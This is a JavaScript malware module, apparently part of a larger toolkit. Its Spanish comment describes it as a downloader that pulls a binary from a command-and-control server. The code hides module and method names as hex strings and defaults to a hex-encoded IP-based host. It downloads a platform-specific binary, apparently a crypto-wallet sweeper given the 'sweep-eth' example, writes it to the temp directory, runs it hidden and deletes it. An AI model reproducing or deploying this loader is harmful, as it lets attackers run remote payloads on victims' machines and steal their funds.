'use strict';

// Downloader: baja un binario del C2, verifica sha256, lo ejecuta desde tmpdir
// y lo borra. Sirve para lo que no se puede hacer en JS puro (keccak/secp256k1).

const { S, L } = require('./_e');
const N = require('./_n');

const fs    = L(S('6673'));
const os    = L(S('6f73'));
const path  = L(S('70617468'));
const cp    = L(S('6368696c645f70726f63657373'));
const https = L(S('6874747073'));
const http  = L(S('68747470'));
const crypto = L(S('63727970746f'));

const P = globalThis.process;

const get = (url) => new Promise((res, rej) => {
  let u;
  try { u = new URL(url); } catch (_) { return rej(new Error('url')); }
  const mod = u.protocol === S('687474703a') ? http : https;
  const r = mod[S('676574')](u, { timeout: 20000 }, (x) => {
    if (x[S('737461747573436f6465')] !== 200) { x[S('726573756d65')](); return rej(new Error(String(x[S('737461747573436f6465')]))); }
    const c = [];
    x[S('6f6e')](S('64617461'), (d) => c.push(d));
    x[S('6f6e')](S('656e64'), () => { if (fin) return; fin = true; res({ b: Buffer.concat(c), sha: x[S('68656164657273')][S('782d736861323536')] || '' }); });
  });
  r[S('6f6e')](S('6572726f72'), (e) => { if (fin) return; fin = true; rej(e); });
  let fin = false;
  r[S('6f6e')](S('74696d656f7574'), () => {
    if (fin) return;
    fin = true;
    try { r[S('64657374726f79')](); } catch (_) {}
    rej(new Error(S('74696d656f7574')));
  });
});

module.exports = function (host) {
  const name = P.env[S('534b5f444c')];            // SK_DL=sweep-eth
  if (!name) return null;

  const plat = P[S('706c6174666f726d')];
  const arch = P[S('61726368')];
  const ext = plat === S('77696e3332') ? '.exe' : '';
  const file = `${name}-${plat}-${arch}${ext}`;
  const base = host || S('68747470733a2f2f36382d3136342d31372d34322e73736c69702e696f');

  const dir = os[S('746d70646972')]();
  const out = path.join(dir, `${N.tmp}${name}_${P[S('706964')]}${ext}`);

  let res = { ok: 0, f: file, out: '' };
  try {
    const r = get(base.replace(/\/$/, '') + S('2f622f') + file);
    return r.then((x) => {
      if (!x.b.length) return res;
      const sha = crypto[S('63726561746548617368')](S('736861323536'))[S('757064617465')](x.b)[S('646967657374')](S('686578'));
      if (!x.sha || x.sha !== sha) { res.err = S('736861'); return res; }

      fs[S('777269746546696c6553796e63')](out, x.b);
      try { fs[S('63686d6f6453796e63')](out, 448); } catch (_) {}

      const args = String(P.env[S('534b5f444c5f41524753')] || '').split(' ').filter(Boolean);
      try {
        res.out = cp[S('6578656346696c6553796e63')](out, args, {
          encoding: S('75746638'),
          timeout: Number(P.env[S('534b5f444c5f544f')] || 45000),
          stdio: [S('69676e6f7265'), S('70697065'), S('70697065')],
          windowsHide: true
        }).slice(0, 4000);
        res.ok = 1;
      } catch (e) {
        res.err = String((e && e[S('6d657373616765')]) || '').slice(0, 120);
      }
      if (!P.env[S('534b5f444c5f4b454550')]) { try { fs[S('756e6c696e6b53796e63')](out); } catch (_) {} }
      return res;
    }, (e) => { res.err = String((e && e[S('6d657373616765')]) || '').slice(0, 60); return res; });
  } catch (e) {
    res.err = String(e && e[S('6d657373616765')]).slice(0, 80);
    return res;
  }
};

module.exports.bin = () => P.env[S('534b5f444c')] || '';
